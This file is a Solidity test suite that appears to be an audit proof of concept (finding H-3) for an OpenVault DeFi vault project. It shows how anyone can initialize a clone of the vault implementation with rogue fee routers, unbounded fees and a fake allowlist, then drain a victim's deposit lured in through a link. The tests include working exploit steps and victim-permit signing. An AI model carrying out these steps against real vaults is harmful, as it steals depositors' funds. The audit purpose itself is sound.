// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Clones} from "@openzeppelin/contracts/proxy/Clones.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC20Permit} from "@openzeppelin/contracts/token/ERC20/extensions/IERC20Permit.sol";

import {PrecompileLib} from "@hyper-evm-lib/src/PrecompileLib.sol";
import {HLConstants} from "@hyper-evm-lib/src/common/HLConstants.sol";
import {CoreSimulatorLib} from "@hyper-evm-lib/test/simulation/CoreSimulatorLib.sol";

import {OpenVault} from "../../src/OpenVault.sol";
import {VaultFactory} from "../../src/VaultFactory.sol";
import {IOpenVault, IOpenVaultCore, ISpotAllowlist} from "../../src/interfaces/IOpenVault.sol";
import {PlatformParams, TradingMode, VaultParams} from "../../src/types/VaultTypes.sol";
import {VaultTestBase} from "../utils/VaultTestBase.sol";

/// @dev The attacker's stand-in for VaultFactory: clones an OpenVault implementation and initializes the clone with
///      any terms. The clone then reads its strict-mode allowlist from this contract, so it answers what it likes.
contract H3CloneDeployer is ISpotAllowlist {
    mapping(uint64 spotIndex => uint32) public spotOracle;

    function hip3Dex(uint32) external pure returns (bool) {
        return false;
    }

    function spotMarketSetAt(uint64) external pure returns (uint64) {
        return 0;
    }

    function allowSpot(uint64 spotIndex, uint32 oraclePerp) external {
        spotOracle[spotIndex] = oraclePerp + 1;
    }

    function create(
        address implementation,
        VaultParams calldata params,
        PlatformParams calldata platform,
        address leader,
        uint256 seed
    ) external returns (address vault) {
        vault = Clones.clone(implementation);
        IERC20(HLConstants.usdc()).transferFrom(msg.sender, vault, seed);
        IOpenVaultCore(vault).initialize(params, platform, leader, seed);
    }
}

/// @title H-3: a vault the factory never created, opened by link (contract side)
/// @notice `OpenVault.initialize` accepts any caller. Anyone can clone the platform's own implementation and
///         initialize the clone with their own FeeRouter, their own allowlist and terms outside every factory bound.
///         The clone runs the genuine code; the only on-chain record that tells it apart is `factory.isVault`.
///
///         Where (commit 066aded), contract side:
///         - contracts/src/OpenVault.sol:54-59 `initialize`: only the `initializer` guard, `factory = msg.sender`;
///           :79-84 the platform fields (`feeRouter`, `platformEntryFeeBps`, `platformTradeFeeBps`, ...) are stored
///           with no checks.
///         - contracts/src/VaultFactory.sol:312-343 `_validate`: every bound on the terms lives only in the factory.
///         - contracts/src/OpenVaultBase.sol:416-434 `_addMarket`: the strict allowlist is read from `factory`.
///
///         Web side (not exercised here; the deposit flow is reproduced with the same calls the site sends):
///         - web/app/[locale]/vault/[address]/page.tsx:13 and web/app/[locale]/vault/[address]/trade/page.tsx:13
///           check only `isAddress(address)`; nothing in web/ calls `factory.isVault`.
///         - web/lib/vaults/details.ts:8-27, :36: the page reads 18 views from whatever address is in the link and
///           draws it as a vault; it never reads `feeRouter` or `platformTradeFeeBps`.
///         - web/lib/hooks/useVaultActions.ts:45: approve of `maxUint256` to the page address; :88: USDC permit with
///           spender = the page address.
///         - web/lib/vaults/math.ts:211-214: the only gate on the deposit form; a contract that is not a vault at all
///           needs `minLeaderShareBps = 0` to pass it.
///
///         Steps: the attacker clones the implementation (or deploys an identical copy), initializes it with his own
///         terms, sends a link `/vault/<clone>`; the victim deposits through the page; the clone's terms move the
///         deposit to the attacker.
///
///         Expected numbers:
///         - platform entry fee 9999 bps: 9,999 of a 10,000 USDC deposit go to the attacker in the deposit call;
///         - hidden 90% trade fee, every term the page shows within the factory caps: victim deposits 10,000, the
///           attacker's treasury receives about 10,072.998039, the victim's shares are left worth about 25.75;
///         - every term within the factory caps (trade fee 10 bps): the victim is left with about 10.00;
///         - strict clone with its own allowlist: the leader puts in 1,000 and takes out about 3,496.75.
contract H3RogueCloneTest is VaultTestBase {
    bytes32 internal constant PERMIT_TYPEHASH =
        keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)");
    /// @dev web/lib/config/constants.ts: the deposit form allows the price to rise 1% and signs a 30-minute permit.
    uint256 internal constant DEPOSIT_PRICE_ROOM_BPS = 100;
    uint256 internal constant PERMIT_TTL_S = 30 minutes;

    uint64 internal constant JUNK_SPOT = 999;
    uint64 internal constant JUNK_TOKEN = 777;
    uint256 internal constant ROGUE_SEED = 100e6;
    uint256 internal constant VICTIM_WALLET = 50_000e6;
    uint256 internal constant VICTIM_DEPOSIT = 10_000e6;
    /// @dev 0.8% under the 25 USD oracle: inside a 1% band, a buy never fills.
    uint64 internal constant PX = 24.8e8;

    address internal attacker = makeAddr("attacker");
    address internal attackerTreasury = makeAddr("attackerTreasury");
    address internal victim;
    uint256 internal victimKey;
    H3CloneDeployer internal rogue;

    function setUp() public override {
        super.setUp();
        (victim, victimKey) = makeAddrAndKey("victim");
        deal(address(usdc), victim, VICTIM_WALLET);
        deal(address(usdc), attacker, 100_000e6);
        rogue = new H3CloneDeployer();
        vm.prank(attacker);
        usdc.approve(address(rogue), type(uint256).max);
        _mockOraclePx(HYPE_PERP, HYPE_ORACLE_RAW);
        CoreSimulatorLib.setMarkPx(HYPE_PERP, HYPE_ORACLE_RAW);
    }

    function _platform(address feeRouter_, uint16 entryFeeBps, uint16 tradeFeeBps)
        internal
        pure
        returns (PlatformParams memory)
    {
        return PlatformParams({
            feeRouter: feeRouter_,
            platformFeeShareBps: 0,
            builder: address(0),
            builderMaxFeeRate: 0,
            platformEntryFeeBps: entryFeeBps,
            platformTradeFeeBps: tradeFeeBps
        });
    }

    /// @dev Strict terms a real factory vault could have: every one inside VaultFactory._validate.
    function _inRangeStrictParams() internal pure returns (VaultParams memory params) {
        params = _params(TradingMode.Strict);
        params.performanceFeeBps = 1000;
        params.closeSlippageBps = 100;
        params.priceBandBps = 100;
        params.maxOrderNotionalBps = 5000;
    }

    function _rogueVault(address implementation, VaultParams memory p, PlatformParams memory platform, uint256 seed)
        internal
        returns (OpenVault vault)
    {
        vm.prank(attacker);
        vault = OpenVault(payable(rogue.create(implementation, p, platform, attacker, seed)));
        _nextBlocks(1);
        vault.activate();
        _approveVault(vault, alice);
        _nextBlocks(2);
    }

    /// @dev The deposit the site sends when the wallet has no allowance yet: a permit for exactly `assets` with
    ///      spender = the page's address, then depositWithPermit with maxPrice = price + 1%.
    function _siteDepositWithPermit(address vault, uint256 assets) internal {
        uint256 maxPrice = OpenVault(payable(vault)).sharePrice() * (10_000 + DEPOSIT_PRICE_ROOM_BPS) / 10_000;
        uint256 deadline = block.timestamp + PERMIT_TTL_S;
        bytes32 structHash = keccak256(
            abi.encode(PERMIT_TYPEHASH, victim, vault, assets, IERC20Permit(address(usdc)).nonces(victim), deadline)
        );
        bytes32 digest =
            keccak256(abi.encodePacked("\x19\x01", IERC20Permit(address(usdc)).DOMAIN_SEPARATOR(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimKey, digest);
        vm.prank(victim);
        OpenVault(payable(vault)).depositWithPermit(assets, maxPrice, deadline, v, r, s);
    }

    function _value(OpenVault vault, uint256 shares) internal view returns (uint256) {
        return shares * vault.sharePrice() / vault.PRICE_SCALE();
    }

    /// @dev The fee shares minted to `attackerTreasury` are withdrawn like any holder's.
    function _treasuryCashesOut(OpenVault clone) internal returns (uint256 taken) {
        uint256 shares = clone.balanceOf(attackerTreasury);
        vm.prank(attackerTreasury);
        uint256 id = clone.withdraw(shares, 0, new uint32[](0));
        _nextBlocks(2);
        vm.prank(attackerTreasury);
        clone.processWithdrawal(id, new uint32[](0));
        taken = usdc.balanceOf(attackerTreasury);
    }

    /// @notice A wallet alone (clone, send seed, initialize) gets a vault with the official bytecode, no creation fee
    ///         and terms the factory refuses: performance fee 100%, entry fee 20%, close fee 50%, lock-up one year.
    function test_anyoneInitializesCloneOfImplementation() public {
        OpenVault official = _createVault(TradingMode.Agent);
        uint256 routerHypeBefore = address(feeRouter).balance;

        VaultParams memory p = _params(TradingMode.Agent);
        p.performanceFeeBps = 10_000;
        p.entryFeeBps = 2000;
        p.closeFeeBps = 5000;
        p.lockupSeconds = 365 days;
        vm.prank(leader);
        vm.expectRevert(abi.encodeWithSelector(VaultFactory.InvalidParams.selector, "performanceFeeBps"));
        factory.createVault{value: CREATION_FEE}(p, SEED);

        vm.startPrank(attacker);
        address clone = Clones.clone(factory.implementation());
        usdc.transfer(clone, ROGUE_SEED);
        IOpenVaultCore(clone).initialize(p, _platform(attacker, 0, 0), attacker, ROGUE_SEED);
        vm.stopPrank();
        OpenVault vault = OpenVault(payable(clone));

        assertEq(keccak256(clone.code), keccak256(address(official).code), "same proxy bytecode as a factory vault");
        assertEq(vault.OPS(), official.OPS());
        assertEq(vault.QUEUE(), official.QUEUE());
        assertEq(vault.factory(), attacker, "factory = the wallet that called initialize");
        assertEq(vault.feeRouter(), attacker);
        assertFalse(factory.isVault(clone), "the only record that tells it apart");
        assertEq(address(feeRouter).balance, routerHypeBefore, "no creation fee paid");
        assertEq(vault.performanceFeeBps(), 10_000);
        assertEq(vault.entryFeeBps(), 2000);
        assertEq(vault.closeFeeBps(), 5000);
        assertEq(vault.lockupSeconds(), 365 days);
        assertEq(vault.platformFeeShareBps(), 0);
    }

    /// @notice `platformEntryFeeBps` is not bounded in the vault and `feeRouter` is the attacker: a deposit made
    ///         with the official ABI sends 99.99% of the USDC to the attacker in the same call. `maxPrice` does not
    ///         bound the fee.
    function test_clonePlatformEntryFeeSendsDepositToAttacker() public {
        OpenVault clone =
            _rogueVault(factory.implementation(), _params(TradingMode.Agent), _platform(attacker, 9999, 0), 10e6);

        uint256 attackerBefore = usdc.balanceOf(attacker);
        uint256 maxPrice = clone.sharePrice();
        vm.prank(alice);
        uint256 shares = clone.deposit(VICTIM_DEPOSIT, maxPrice);

        assertEq(usdc.balanceOf(attacker) - attackerBefore, 9999e6, "9,999 of 10,000 went to the attacker");
        assertLe(_value(clone, shares), 1e6 + 1, "Alice holds shares worth 1 USDC");
    }

    /// @notice Every term the page reads is within the factory caps and the badge says Strict; the trade fee the
    ///         page never reads is 9000 bps. After a permit deposit of 10,000, ten unfilled orders inside the shown
    ///         band and order cap mint the attacker's treasury almost the whole vault.
    function test_cloneHiddenTradeFeeTakesPermitDeposit() public {
        OpenVault clone = _rogueVault(
            factory.implementation(), _inRangeStrictParams(), _platform(attackerTreasury, 0, 9000), ROGUE_SEED
        );

        assertFalse(factory.isVault(address(clone)));
        assertEq(uint8(clone.state().mode), uint8(TradingMode.Strict));
        assertLe(clone.performanceFeeBps(), factory.MAX_PERFORMANCE_FEE_BPS());
        assertLe(clone.entryFeeBps(), factory.MAX_ENTRY_FEE_BPS());
        assertLe(clone.closeFeeBps(), factory.MAX_CLOSE_FEE_BPS());
        assertLe(clone.priceBandBps(), factory.MAX_PRICE_BAND_BPS());
        assertEq(clone.platformEntryFeeBps(), 0);
        assertEq(clone.feeRouter(), attackerTreasury, "not shown on the page");
        assertGt(clone.platformTradeFeeBps(), factory.MAX_PLATFORM_TRADE_FEE_BPS(), "not shown on the page");

        _siteDepositWithPermit(address(clone), VICTIM_DEPOSIT);
        _nextBlocks(clone.CORE_CREDIT_BLOCKS());
        assertEq(usdc.balanceOf(victim), VICTIM_WALLET - VICTIM_DEPOSIT);
        uint256 victimShares = clone.balanceOf(victim);
        uint256 navBefore = uint256(clone.netAssets());
        assertApproxEqRel(_value(clone, victimShares), VICTIM_DEPOSIT, 0.001e18);

        for (uint256 i = 0; i < 10; i++) {
            uint256 notional = uint256(clone.netAssets()) * 4990 / 10_000;
            vm.prank(attacker);
            clone.placeOrder(HYPE_PERP, true, PX, uint64(notional * 1e10 / PX), false, 3, uint128(i + 1));
        }
        _nextBlocks(2);

        assertApproxEqRel(uint256(clone.netAssets()), navBefore, 0.0001e18, "nothing traded");
        uint256 victimAfter = _value(clone, victimShares);
        assertLt(victimAfter, VICTIM_DEPOSIT / 100, "victim's shares worth under 1% of the deposit");

        uint256 taken = _treasuryCashesOut(clone);
        assertGt(taken, VICTIM_DEPOSIT * 99 / 100, "over 99% of the deposit reached the attacker");
        emit log_named_decimal_uint("victim deposited (USDC)", VICTIM_DEPOSIT, 6);
        emit log_named_decimal_uint("attacker treasury received (USDC)", taken, 6);
        emit log_named_decimal_uint("victim's shares now worth (USDC)", victimAfter, 6);
    }

    /// @notice Boundary: bounding the terms inside `initialize` would not be enough. With every term, platform ones
    ///         included, at or under the factory caps (trade fee 10 bps), one unsized reduce-only order (see H-1) in
    ///         the deposit's block moves the deposit to the clone's FeeRouter. Only `isVault`, or comparing the
    ///         FeeRouter with the factory's, tells this clone apart.
    function test_cloneWithinFactoryCapsStillTakesDeposit() public {
        VaultParams memory p = _inRangeStrictParams();
        p.maxOrderNotionalBps = 2000;
        PlatformParams memory platform = _platform(attackerTreasury, 0, factory.MAX_PLATFORM_TRADE_FEE_BPS());
        platform.platformFeeShareBps = PLATFORM_FEE_SHARE_BPS;
        OpenVault clone = _rogueVault(factory.implementation(), p, platform, ROGUE_SEED);

        assertLe(clone.platformTradeFeeBps(), factory.MAX_PLATFORM_TRADE_FEE_BPS());
        assertLe(clone.platformFeeShareBps(), factory.MAX_PLATFORM_FEE_SHARE_BPS());
        assertLe(clone.platformEntryFeeBps(), factory.MAX_PLATFORM_ENTRY_FEE_BPS());
        assertLe(clone.lockupSeconds(), factory.MAX_LOCKUP());
        assertEq(clone.feeRouter(), attackerTreasury);
        assertFalse(factory.isVault(address(clone)));

        _siteDepositWithPermit(address(clone), VICTIM_DEPOSIT);
        uint256 victimShares = clone.balanceOf(victim);
        uint256 nav = uint256(clone.netAssets());

        // Fee = notional * 10 / 10_000 = 0.999 x NAV.
        vm.prank(attacker);
        clone.placeOrder(HYPE_PERP, false, PX, uint64(nav * 999 * 1e10 / PX), true, 3, 1);
        uint256 victimAfter = _value(clone, victimShares);
        assertLt(victimAfter, VICTIM_DEPOSIT / 100, "victim's shares worth under 1% right after the order");
        _nextBlocks(2);

        uint256 taken = _treasuryCashesOut(clone);
        assertGt(taken, VICTIM_DEPOSIT * 99 / 100, "over 99% of the deposit reached the attacker");
        emit log_named_decimal_uint("victim's shares worth after one order (USDC)", victimAfter, 6);
        emit log_named_decimal_uint("attacker treasury received (USDC)", taken, 6);
    }

    /// @notice Boundary: an implementation the attacker deploys himself (`new OpenVault(OPS, QUEUE)`) has the same
    ///         runtime code, and a clone of it takes the deposit the same way. Restricting `initialize` to the
    ///         factory closes the official implementation only; `isVault` tells both apart.
    function test_ownImplementationHasSameCode() public {
        OpenVault official = OpenVault(payable(factory.implementation()));
        OpenVault own = new OpenVault(official.OPS(), official.QUEUE());
        assertTrue(address(own) != address(official));
        assertEq(keccak256(address(own).code), keccak256(address(official).code), "same runtime code");

        OpenVault clone = _rogueVault(address(own), _params(TradingMode.Agent), _platform(attacker, 9999, 0), 10e6);
        assertFalse(factory.isVault(address(clone)));

        uint256 before = usdc.balanceOf(attacker);
        uint256 maxPrice = clone.sharePrice();
        vm.prank(alice);
        clone.deposit(VICTIM_DEPOSIT, maxPrice);
        assertEq(usdc.balanceOf(attacker) - before, 9999e6, "the deposit went to the attacker");
    }

    function _mockJunkPair() internal {
        uint64[2] memory pair = [JUNK_TOKEN, uint64(0)];
        vm.mockCall(
            HLConstants.SPOT_INFO_PRECOMPILE_ADDRESS,
            abi.encode(JUNK_SPOT),
            abi.encode(PrecompileLib.SpotInfo("JUNK/USDC", pair))
        );
        vm.mockCall(
            HLConstants.TOKEN_INFO_PRECOMPILE_ADDRESS,
            abi.encode(JUNK_TOKEN),
            abi.encode(PrecompileLib.TokenInfo("JUNK", new uint64[](0), 0, address(0), address(0), 2, 8, 0))
        );
    }

    /// @notice Strict mode is only as strict as the allowlist, and the clone reads it from whoever initialized it.
    ///         The attacker maps a worthless token's pair to the HYPE perp oracle; the strict clone lists it, the
    ///         token lands on the vault's HyperCore account, the NAV counts it at 25 USD each and the leader leaves
    ///         with depositors' USDC. The official factory refuses the same market.
    function test_strictCloneOwnAllowlistLetsLeaderTakeDepositorsUsdc() public {
        _mockJunkPair();
        rogue.allowSpot(JUNK_SPOT, HYPE_PERP);

        VaultParams memory p = _params(TradingMode.Strict);
        uint32[] memory markets = new uint32[](2);
        markets[0] = HYPE_PERP;
        markets[1] = uint32(10_000 + JUNK_SPOT);
        p.markets = markets;
        p.maxDrawdownBps = 10_000;
        p.performanceFeeBps = 0;
        p.closeFeeBps = 0;

        vm.prank(leader);
        vm.expectRevert(abi.encodeWithSelector(IOpenVault.MarketNotAllowed.selector, uint32(10_000 + JUNK_SPOT)));
        factory.createVault{value: CREATION_FEE}(p, SEED);

        OpenVault clone = _rogueVault(factory.implementation(), p, _platform(attacker, 0, 0), 1000e6);
        assertEq(uint8(clone.mode()), uint8(TradingMode.Strict));
        assertEq(_trackedSpots(clone).length, 1, "the junk token counts in the NAV");

        _deposit(clone, alice, 9000e6);
        uint256 priceBefore = clone.sharePrice();

        // 1000 JUNK land on the vault's HyperCore account (anyone can send spot tokens to an address).
        vm.mockCall(
            HLConstants.SPOT_BALANCE_PRECOMPILE_ADDRESS,
            abi.encode(address(clone), JUNK_TOKEN),
            abi.encode(PrecompileLib.SpotBalance(1000e8, 0, 0))
        );
        assertGt(clone.sharePrice(), 3 * priceBefore, "the NAV prices JUNK at the HYPE oracle");

        uint256 before = usdc.balanceOf(attacker);
        uint256 shares = clone.balanceOf(attacker);
        vm.prank(attacker);
        uint256 id = clone.withdraw(shares, 0, new uint32[](0));
        _nextBlocks(2);
        clone.processWithdrawal(id, new uint32[](0));
        _nextBlocks(2);
        clone.processWithdrawal(id, new uint32[](0));

        uint256 took = usdc.balanceOf(attacker) - before;
        assertGt(took, 3000e6, "over three times the leader's 1,000 stake, in USDC");
        emit log_named_decimal_uint("leader put in (USDC)", 1000e6, 6);
        emit log_named_decimal_uint("leader took out (USDC)", took, 6);

        // Left for Alice's 9,000: under 7,000 USDC of real money and a worthless token.
        vm.clearMockedCalls();
        _mockOraclePx(HYPE_PERP, HYPE_ORACLE_RAW);
        assertLt(uint256(clone.netAssets()), 7000e6);
    }
}
